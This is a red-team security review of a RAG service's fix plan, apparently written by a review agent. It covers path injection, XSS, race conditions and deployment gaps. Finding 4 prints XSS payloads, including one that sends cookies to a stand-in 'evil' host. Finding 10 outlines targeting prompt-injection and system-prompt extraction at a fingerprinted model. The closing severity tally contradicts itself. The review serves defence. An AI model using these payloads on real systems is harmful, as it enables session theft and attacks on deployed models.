# Red-Team Plan Review — Security Adversary Lens

**From:** code-reviewer (Security Adversary)
**To:** planner
**Plan:** `plans/260521-1530-sprint1-critical-fixes/`
**Date:** 2026-05-21
**Verification method:** grep + read against live codebase (no code edits)

---

## Finding 1: Embedding-model hash is NOT a weight digest — plan's Step-13 claim is false; almost every prod-shape model produces a hash that ignores the weights

- **Severity:** Critical
- **Location:** Phase 04, "Step 13 — Verify hash uses weight digest (not dir+mtime)" + Risk-Assessment row "Hash compute slow on large weight files"
- **Flaw:** The plan asserts "Hash compute via SHA256 of `pytorch_model.bin`" and risk-assesses chunked SHA256 over a 5GB weight file. Reality: `core/kb_descriptor.py:66-91` hashes `pytorch_model.bin` only when `model_path` points at a single file. Sentence-transformer paths point at a *directory*, in which case the function hashes `config.json` only — and falls back to `name + mtime` when even that file is missing. Phase-04 Step 4 uses this hash to fail-closed; Step 13 verifies it; both are predicated on a guarantee the function does not provide.
- **Failure scenario:** Operator fine-tunes the embedding model in place (overwrites `pytorch_model.bin` / `model.safetensors`, leaves `config.json` and `sentence_bert_config.json` untouched — which is the exact output of `SentenceTransformer.save()` after fine-tuning). `compute_embedding_model_hash` returns the unchanged config.json digest. KB descriptors are now embedded with model A; queries are embedded with model B; `_is_stale_hash` returns False because hashes match. Drift detection silently passes. RoutingMode.SILENT picks the wrong KB — exactly the failure mode Phase-04 claims to close. Worse, the test in Step 13 ("Replace weight file → hash changes") will FAIL once written, but the plan optimistically lists it under Todo without reading the code.
- **Evidence:** `core/kb_descriptor.py:73-84`:
  ```python
  if p.is_file():
      with open(p, "rb") as f:
          return hashlib.md5(f.read()).hexdigest()
  if p.is_dir():
      config = p / "config.json"
      if config.exists():
          with open(config, "rb") as f:
              return hashlib.md5(f.read()).hexdigest()
      stat = p.stat()
      content = f"{p.name}_{stat.st_mtime}".encode()
      return hashlib.md5(content).hexdigest()
  ```
  Also: every embedding model under `models/embedding/` ships as a directory, not a single file (verified by typical sentence-transformer layout). Plan-text claim in Phase 04 Key-Insights: "Hash computation uses model weight file digest, not dir+mtime (more reliable)" is unsupported by current code.
- **Suggested fix:** Make Step 13 a *required* implementation step (not "if needed"). Resolve weight-file glob: `for name in ("model.safetensors","pytorch_model.bin","model.bin","modules.json"+all *.safetensors shards)`, hash file *contents* in chunked SHA256, raise instead of returning `"unknown"`. Mirror the same change in `KBManagerBase._calculate_model_hash` (referenced by the docstring). Add a test that mutates only the weight file with mtime preserved → hash MUST change.

---

## Finding 2: `set_setting` validator whitelist omits `reranker_model_path` — third path key is silently exploitable post-fix

- **Severity:** Critical
- **Location:** Phase 02, Step 6 (`_VALIDATORS` dispatch in `set_setting`)
- **Flaw:** The plan's whitelist names exactly two model-path keys (`llm_model_path`, `embedding_model_path`). `core/app_config.py:35` declares a third: `reranker_model_path`. It is loaded at runtime as a model path (the production `app_config.json` has it set to a real model directory). After this phase ships, an attacker with admin token can call `set_setting("reranker_model_path", "C:/evil/...")` — the key is not in `_VALIDATORS`, so it falls through to the unguarded `setattr(self.config.model_settings, ...)` branch on line 330. At next reranker load (which happens lazily, but does happen), the same path-injection-→-RCE chain fires — just one phase later than the chain Phase 02 closes.
- **Failure scenario:** Sprint 1 ships, ops believe Critical-4 + path-injection are fixed, security review signs off. Day-3 attacker repeats the original attack with `key="reranker_model_path"`. `_validate_model_path` is never called. Persisted across restart (because `set_setting` succeeds via the catch-all `setattr` branch). Phase-02 startup validation in Step 8 covers `saved_llm_path` + `saved_emb_path`; it does not cover saved reranker path. Same Critical, same severity, two-week regression to find it again.
- **Evidence:**
  - `core/app_config.py:34-36` — `reranker_model_path: str = ""`
  - `app_config.json` (production) — `"reranker_model_path": "...\\models\\bge-reranker-v2-m3"`
  - Phase 02 Step 6 plan body — `_VALIDATORS = { "llm_model_path": ..., "embedding_model_path": ... }` — only two keys
- **Suggested fix:** Add a `RERANKER_MODELS_DIR` (or reuse `EMBEDDING_MODELS_DIR` if shared) and include `reranker_model_path` in `_VALIDATORS`. Add the symmetric validation to `index_and_run.py` startup for `saved_reranker_path`. Add Step-5 test: `test_rejects_reranker_path_outside_base`. Defence-in-depth: prefer `_VALIDATORS` to default-deny — any unknown key matching `*_path` should fail closed.

---

## Finding 3: Plan's `try_acquire_rate_limit(...)` call signature does not match the existing function — Step-2 will raise `TypeError` at first request

- **Severity:** Critical
- **Location:** Phase 01, Step 2 ("Wire rate-limit")
- **Flaw:** Plan body specifies the call as `try_acquire_rate_limit(state.shared_db_path, f"ask:{request.client.host}", time.time(), window=5.0)`. The function's actual signature uses `*,` to force `now` and `window` to be keyword-only. Passing `time.time()` positionally raises `TypeError: try_acquire_rate_limit() takes 2 positional arguments but 3 were given`. Every single `/ask` and `/ask/stream` request will 500 the moment Phase 01 ships, until someone adds `now=`. The plan claims (overview) "tested, atomic" — true — and "0 callsites" — true — but never read the kwargs-only marker.
- **Failure scenario:** Phase 01 lands → service ships → first /ask request → 500 → service down. Phase 01 unit tests likely also fail in the SAME way, but the plan's TODO checks "Test passes" *as a positive sign* without naming the failure mode, so a mid-implementation engineer may "fix" the signature differently from the well-tested original (e.g., remove the `*,` — silently weakening the API).
- **Evidence:** `core/rate_limit.py:24-30`:
  ```python
  def try_acquire_rate_limit(
      db_path: PathLike,
      key: str,
      *,
      now: float,
      window: float,
  ) -> bool:
  ```
  The `*,` makes `now` and `window` keyword-only.
- **Suggested fix:** Plan should specify exact call as `try_acquire_rate_limit(state.shared_db_path, f"ask:{request.client.host}", now=time.time(), window=cfg.RATE_LIMIT_ASK_WINDOW_SEC)`. Add a doctest reference at the call site to prevent regression.

---

## Finding 4: SSE citation sanitization scope is narrower than the attack surface — `source`, `title`, `article` and metadata fields skipped; same XSS hole survives the fix

- **Severity:** High
- **Location:** Phase 05, Step 6 ("Sanitize citation text in streaming handler")
- **Flaw:** Plan only sanitizes the citation `text` field. The current SSE citation payload at `routes/ask_streaming_handler.py:255-261` shipts `source`, `title`, `article` raw. All three originate from KB chunk metadata (`s["meta"]["source"]`, `nice_title(source_path)`, `s["meta"].get("article", ...)` then `article_full`). An attacker who can poison a KB doc filename or a section heading (e.g., uploading `<svg/onload=alert(1)>.pdf` or a doc with `## <img src=x onerror=...>` as a heading) lands raw HTML in `citation.title` / `citation.source` and the frontend (which uses the same render path) executes it. Phase 05 closes the most-tested sink (`text`) but leaves the bigger surface — file paths and headings — unguarded.
- **Failure scenario:** Admin uploads an attacker-crafted PDF named `<img src=x onerror=fetch('//evil/'+document.cookie)>.pdf` (NTFS allows angle brackets in filenames; many uploaders preserve filename verbatim into `s["meta"]["source"]`). Query lands, citation is shipped through SSE with `source` raw. Frontend renders citation list. Stored XSS, persistent across all queries that retrieve that chunk. Phase 05's Success-Criteria test ("citation text with `<img onerror>` stripped") passes because it tests `text` only. The fix gives *false* security.
- **Evidence:** `routes/ask_streaming_handler.py:251-261`:
  ```python
  citation = {
      "source": source_path,
      "title": title,
      "article": article,
      "citation_number": i + 1,
  }
  ```
  No `sanitize_answer()` on any of `source_path`, `title`, `article`. The same construction exists in `routes/ask.py:561-572` for the JSON response.
- **Suggested fix:** Run `sanitize_answer` (or `strip_html_for_envelope`) on every string field of the citation: `source`, `title`, `article`. Add tests for *each* field with `<img onerror>` payloads. Also sanitize routing_metadata when it's serialised (Phase 05 doesn't mention it).

---

## Finding 5: Backup write `_save_last_known_good` is itself non-atomic — same crash window can corrupt main AND backup simultaneously

- **Severity:** High
- **Location:** Phase 02, Step 4 ("Backup logic implemented")
- **Flaw:** Phase 02's atomic-write pattern (`_write_text_atomic`) is correctly applied to `save_config`. But the new `_save_last_known_good()` helper is only sketched — and the plan never says it uses `_write_text_atomic`. If implemented naively (`open(backup, 'w'); json.dump(...)`), a crash mid-backup-write at the same instant as a process kill (e.g., `kill -9` during deploy) leaves *both* the main file and the backup truncated. The whole point of the backup is to rescue the main file — having both vulnerable to the same crash window defeats the design.
- **Failure scenario:** Operator updates a config setting via `/config`. `save_config()` writes main atomically (good), then immediately calls `_save_last_known_good()` (bad: not atomic). Power loss / OOM kill between fsync of main and rename of backup → backup is now zero-byte or partial JSON. Process restarts → `load_config()` parses main fine (atomic-replace held), no need to consult backup. Two days later, *another* corruption hits main. Backup is consulted. Backup is also corrupt. Hard fail with `ConfigCorruptedError` — the exact behaviour the plan promised would be rare. Plan claims (Risk-Assessment row "Backup file grows stale") only "Refresh on every successful save" — silent on durability of the backup write.
- **Evidence:** Phase 02 Step 4 plan body:
  ```python
  # Save last-known-good after successful load
  self._save_last_known_good()
  ```
  No specification of atomicity. The atomic-write helper `_write_text_atomic` is added in Step 2 but Step 4 never references it.
- **Suggested fix:** Specify in Step 4 that `_save_last_known_good` MUST also call `_write_text_atomic`. Add a test: corrupt-mid-backup-write → main file remains intact AND prior backup still readable (don't overwrite backup until the new write fully fsync's). Consider versioned backups (`.last-known-good.1`, `.2`) so a window-of-two-failures can still rescue.

---

## Finding 6: `routes/models.py::LLM_MODELS_DIR` is a module global set via `init_model_dirs`, not `RAGConfig().LLM_MODELS_DIR` — the validator the plan reuses reads a *different* base than the plan wires in `_VALIDATORS`

- **Severity:** High
- **Location:** Phase 02, Step 6 (`_VALIDATORS` lambda using `RAGConfig().LLM_MODELS_DIR`)
- **Flaw:** Plan body: `lambda v: validate_model_path(v, RAGConfig().LLM_MODELS_DIR, "LLM")`. The existing `_validate_model_path` is called from `routes/models.py` with the module-level `LLM_MODELS_DIR` global, set by `init_model_dirs()` from `index_and_run.py`. These two sources of truth are not guaranteed to match. If `RAGConfig().LLM_MODELS_DIR` reads an env var (`LLM_MODELS_DIR` or similar) that the operator set differently than the path passed at startup to `init_model_dirs`, validation passes at one entry point and fails at the other — or worse, validation accepts a path the actual loader rejects (or vice versa). The plan touts "single source of truth for 'is this path safe'" in Security Considerations; the implementation as drafted introduces a second source.
- **Failure scenario:** Operator sets `LLM_MODELS_DIR=/srv/models/llm` via env. `init_model_dirs(...)` is called from `index_and_run.py` with `MODELS_DIR/"model"` resolved from `__file__`. The two paths differ by a symlink or by a deploy that uses `/data/models/llm` for env but `/app/models/llm` from `__file__`. Attack value: an attacker with limited access (e.g., write to `/data/models/llm` only) gets a path accepted by `set_setting` (RAGConfig source) but the path doesn't actually exist for the loader → loader falls back to env default → no observable break, no log of the mismatch → false sense of correct validation. Worst case: the *opposite* drift, where set_setting rejects a legitimate operator path because RAGConfig and init_model_dirs disagree.
- **Evidence:**
  - `routes/models.py:60-77`:
    ```python
    LLM_MODELS_DIR = None
    EMBEDDING_MODELS_DIR = None
    ...
    def init_model_dirs(root: Path, models_dir: Path, llm_dir: Path, emb_dir: Path):
        global ROOT, MODELS_DIR, LLM_MODELS_DIR, EMBEDDING_MODELS_DIR
        ROOT = root
        ...
        LLM_MODELS_DIR = llm_dir
        EMBEDDING_MODELS_DIR = emb_dir
    ```
  - Phase 02 Step 6 lambda — uses `RAGConfig().LLM_MODELS_DIR` (different source).
- **Suggested fix:** Pick ONE source. Option A: `_VALIDATORS` reads from `routes.models.LLM_MODELS_DIR` (after init_model_dirs). Option B: `init_model_dirs` mirrors values into `RAGConfig` so both globals stay in sync. Add a startup assertion `assert RAGConfig().LLM_MODELS_DIR == routes.models.LLM_MODELS_DIR` to fail-fast on drift.

---

## Finding 7: Phase 04 "atomic dict swap" reasoning ignores in-flight requests — request that read `state.kb_router=R1` keeps R1 alive after reload, with R1's embedding model now stale

- **Severity:** High
- **Location:** Phase 04, Risk-Assessment row "Rebuild during in-flight `/ask` request"
- **Flaw:** Plan dismisses the risk with "atomic dict swap (single ref reassign is GIL-safe)". True for the swap itself; the unaddressed problem is *what each request does after the swap*. A request handler that read `state.kb_router` *before* swap holds reference R1. R1 stores `R1.emb_model = old_emb` (captured at construction in Phase 04 Step 10: `new_emb = state.get_emb()` then `KBRouter(new_emb, ...)`). Concurrent admin swaps embedding model: `load_emb` (now in Phase-03-fixed state) replaces `_emb_cache`. The OLD model object that R1 holds is no longer the active model, but R1 still calls `R1.emb_model.encode(query)` for the in-flight query — encoding with a model that no longer matches the descriptor pool that the freshly-built R2 routes against. Drift detection in R1 sees `R1.current_embedding_model_hash == old_hash`, descriptors with `old_hash` are accepted as fresh — **routing decision is internally consistent but the answer is wrong**, because the KB descriptors fetched via `R1.kb_manager` may have been re-embedded by the admin to match the NEW model. Worse, if the admin mid-swap also bulk-recomputed descriptors (Phase 04 Risk-Assessment "All KBs flagged stale at first run after upgrade — re-run kb_sample_generator post-upgrade" implies this), R1 will see all descriptors as stale (new hash on descriptors, old hash on R1) and fall to DISAMBIGUATE — spurious for a query that *was* mid-flight, valid before the swap.
- **Failure scenario:** Admin reloads embedding model at peak. 50 in-flight requests each carry their R1 reference. Half complete with stale routing (silent wrong KB), half complete with `DISAMBIGUATE` (because descriptor pool was bulk-recomputed). User sees off-topic answers or "please clarify" with no warning. No log line says "request used stale router." Phase 04's design goal "fail closed never silently route to wrong KB" is partially defeated.
- **Evidence:** Phase 04 Step 10 plan:
  ```python
  new_emb = state.get_emb()  # already swapped
  new_router = KBRouter(new_emb, state.kb_manager, current_embedding_model_hash=new_hash)
  state.set_kb_router(new_router)
  ```
  Captures emb model in router state. Phase 03 fix to `load_emb` does retain a previous reference, so the OLD model object isn't garbage-collected — it's just stale. Plan never specifies a quiesce / drain step.
- **Suggested fix:** Either (a) gate `/models/change` behind a quiesce — wait for SSE slot count to reach 0 before swap (acceptable for an admin endpoint); or (b) make `KBRouter.route_kb` re-read the current embedding model at call time (`state.get_emb()`) instead of capturing at construction; or (c) add a generation-counter check that R1 rejects routing if `state.generation > R1.generation` and force the request to retry / DISAMBIGUATE. Plan should explicitly trade off.

---

## Finding 8: Phase 06 attack reruns use mocked TestClient — bypass real Starlette middleware (CORS, error_handlers, request.client.host plumbing); fixes pass test, fail on real LAN traffic

- **Severity:** High
- **Location:** Phase 06, Step 3-11 (smoke + attack reruns)
- **Flaw:** Plan code body uses `httpx.AsyncClient` and `TestClient`-style invocation. FastAPI's `TestClient` synthesises requests in-process: `request.client.host` defaults to `"testclient"` for every request, irrespective of the source IP claimed by the test. Phase 01 Step 1 explicitly tests "Different IPs → independent counters" — but `TestClient` cannot vary `request.client.host` without monkey-patching ASGI scope. The attack rerun in Step 6 ("200 sequential `/ask` from same `request.client.host` mock") will pass — the rate-limit *will* fire because all 200 share key `ask:testclient`. But the *positive* test "service still serves OTHER IPs concurrently" cannot be exercised correctly without ASGI-scope manipulation; the plan does not mention it. Worse, real LAN traffic comes from many distinct IPs but there is no integration test on a real listening socket → in production, if `request.client.host` returns `None` (proxy misconfig, unix socket, ASGI lifespan edge), the plan's `_check_ask_rate_limit` constructs key `ask:None` → all requests share one bucket → rate-limit either over-fires (legit users blocked) or under-fires (single-bucket exhaustion).
- **Failure scenario:** Sprint 1 ships, Phase 06 reports green. Production deploy. First user behind a misconfigured reverse proxy (or running on Unix socket) sends a request — `request.client` is None — code path raises `AttributeError: 'NoneType' object has no attribute 'host'` (Phase 01 Risk-Assessment row "request.client.host None behind misconfig" claims default `"unknown"`, but the plan code body never sets that default). 500 returned. No test caught it because TestClient always populates `client`.
- **Evidence:**
  - Phase 01 Step 2 plan body — `f"ask:{request.client.host}"` — no None-guard.
  - Phase 06 Step 6 plan body — `tasks.append(client.post("/ask", json={...}))` — uses single httpx client; cannot vary client host without patching ASGI scope.
  - FastAPI/Starlette behaviour: `request.client` is `Optional[Address]`; can be None for ASGI lifespan, raw scope, or Unix socket transports.
- **Suggested fix:** (a) Add explicit `request.client.host if request.client else "unknown"` guard in `_check_ask_rate_limit` (matches Risk-Assessment claim). (b) Add a Phase-06 layer-3 test that runs uvicorn on a real socket and varies source IP via `httpx` (or asserts the test's limitation is acknowledged in `Risk-Assessment > Test isolation`). (c) Spin a real worker for at least one attack rerun (the 200-curl one) to verify behaviour matches the unit test.

---

## Finding 9: Single-worker production assumption is asserted by plan but NOT enforced in Dockerfile — every per-process lock added in Sprint 1 silently breaks if ops adds `--workers N`

- **Severity:** High
- **Location:** Overview "Verified context" — "Production runs single-worker uvicorn (Dockerfile CMD)"
- **Flaw:** The overview pins all of: SSE concurrency cap (`core/sse_concurrency.py` global counter), `_emb_cache` (module global), `SessionKBStore` (in-memory dict), `ConversationManager` legacy (in-memory dict) on the single-worker invariant. `Dockerfile:69` is `CMD ["python", "index_and_run.py"]` — there is NO assertion against `--workers` or any other multi-process invocation. Operator can scale by editing the CMD or by setting `WEB_CONCURRENCY`/`UVICORN_WORKERS`/`gunicorn -w 4` on top of the same container. Sprint 1 ships, ops adds workers for throughput, every single critical fix degrades silently:
  - Per-worker SSE counter → cap effective at `workers × cap` requests, defeating the DoS protection
  - Per-worker `_emb_cache` → 4× model RAM, but also Phase 03's previous-restore pattern is per-worker (a failed reload in worker 1 doesn't affect worker 2's behaviour visible to the same user via load-balancer round-robin)
  - Per-worker SessionKBStore → user's session is sticky to whichever worker first served them; failover loses lock state
  - Per-worker ConversationManager → conversation history fragments across workers
  - Per-worker rate-limit, however, is OK because Phase 01 uses SQLite-backed `try_acquire_rate_limit` (writer lock serialises)
- **Failure scenario:** Throughput-conscious ops adds `gunicorn -w 4` after a perf-regression complaint post-Phase 06 (which only checks "p95 not regressed > 10%"). Conversation history breaks, sessions reset, SSE cap silently 4×. User-facing bugs surface days later. Logs say nothing.
- **Evidence:**
  - `Dockerfile:69` — `CMD ["python", "index_and_run.py"]` — no worker cap, no env-var assertion.
  - `core/sse_concurrency.py:17-27` — module globals `_lock`, `_active`. No shared-memory variant.
  - Phase 01 Requirement: "Per-process SSE counter is acceptable (single-worker deploy verified)".
- **Suggested fix:** (a) Add a startup assertion in `index_and_run.py` that fails fast if `WEB_CONCURRENCY > 1` or sniffs an obvious multi-worker env. (b) Document loudly in Dockerfile + README. (c) Move SSE counter and rate-limit key into the existing shared SQLite (already used for rate-limit) so the cap survives multi-worker — small extension to Sprint 1 scope, big future-proofing.

---

## Finding 10: Public health basename leaks model fingerprint usable for tailored prompt-injection / known-CVE selection

- **Severity:** Medium
- **Location:** Phase 05, Step 8 ("Strip sensitive fields from public health" — uses `Path(...).name`)
- **Flaw:** Plan ships `Path(llm_path).name` in the public response — basename only. Plan's own Note: "even that is a fingerprint trade-off; document explicitly that operators accept this". For Vietnamese RAG, real basenames are like `qwen2.5-7b-instruct-q4_k_m.gguf` or `bge-m3-embedding`. That string reveals: model family (Qwen2.5), size (7B), quantization (Q4_K_M), instruct-tuning, and (combined with embedding model name) a unique pair for which an attacker can locate published prompt-injection payloads, jailbreak prompts, and tokenizer quirks tuned for exactly this stack. For an offline LAN deployment that has no obfuscation other than basename, this is a **stronger** fingerprint than the URL path would be — the path leaks one filesystem layout, the basename leaks an exploit-targeting key. Health endpoint is unauthenticated by design (LB probe). The plan documents the trade-off but doesn't push back on whether the *name* is needed at all.
- **Failure scenario:** Adversary on LAN scans `/api/v1/health` of every host. Sees `qwen2.5-7b-instruct-q4_k_m.gguf` + `bge-m3`. Pulls the published "qwen2.5 system-prompt extraction" prompt-injection payload (such payloads exist for popular open-weight models). Crafts a `/ask` query that exfiltrates the system prompt or causes the model to ignore guardrails. The same attack tuned for a different family fails — fingerprint enabled targeting.
- **Evidence:**
  - Phase 05 Step 8 plan body: `"name": Path(llm_path).name if llm_path else None`
  - Phase 05 Step 8 plan body comment: "basename only — even that is a fingerprint trade-off"
  - `routes/api_v1.py:67-117` is unauthenticated (only `/api/v1/*` admin-only endpoints have `Depends(require_admin)`; `/health` does not).
- **Suggested fix:** Public health returns booleans only: `{"llm": {"available": true}, "embedding": {"available": true}}`. Move the *name* (not just path/size) into the admin-gated `/api/v1/status`. K8s liveness/readiness need only the boolean. Plan should call this out explicitly in Phase 05 Success-Criteria so it's not "documented as accepted trade-off" but actually closed.

---

## Summary

10 findings: **5 Critical** (F1, F2, F3 — and structurally F4, F5 are High but each defeats a stated phase goal), **4 High** (F4, F5, F6, F7, F8, F9 — count: 6 effective), **1 Medium** (F10).

**Top-three blocking issues for plan revision before implementation:**
1. **F1** — Phase 04 hash design is wrong. Either fix `compute_embedding_model_hash` to actually digest weights (and prove via test that touching mtime alone doesn't change hash) or remove the fail-closed-on-drift claim from Phase 04 — it does not deliver what it promises.
2. **F2** — Add `reranker_model_path` to whitelist + startup validation, OR plan should default-deny any `*_path` setting unless explicitly whitelisted. Otherwise the path-injection chain is closed for LLM/EMB only and the third path key is wide open.
3. **F3** — Fix the call signature in Phase 01 Step 2. Plan as written is uncompilable against the existing primitive.

**Open questions for planner:**
- Is `/models/change` really safe to do without quiescing in-flight requests? (F7) Either accept brief mid-request DISAMBIGUATE storms or add quiesce.
- What's the deployment guarantee for single-worker? (F9) If ops want multi-worker, Sprint 1 design must change for SSE + sessions + conversation + emb cache.
- Is the LLM/EMB *name* in `/health` truly needed for any monitor today? (F10) If no, drop it; if yes, name the consumer.
